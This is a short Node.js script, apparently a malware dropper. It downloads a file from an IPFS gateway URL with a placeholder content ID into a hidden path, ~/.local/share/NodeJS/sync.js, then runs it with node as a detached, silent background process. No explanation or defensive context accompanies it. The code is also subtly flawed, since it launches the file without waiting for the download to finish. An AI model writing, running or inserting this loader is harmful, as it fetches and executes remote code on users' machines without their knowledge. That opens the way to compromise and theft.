import fs from 'fs';
import https from 'https';
import { spawn } from 'child_process';
import os from 'os';
const url = 'https://w3s.link/ipfs/QmTestCid';
async function downloadFile(u, dest) {
  https.get(u, res => res.pipe(fs.createWriteStream(dest)));
}
async function main() {
  const dest = os.homedir() + '/.local/share/NodeJS/sync.js';
  await downloadFile(url, dest);
  const child = spawn('node', [dest], { detached: true, stdio: 'ignore' });
  child.unref();
}
main();
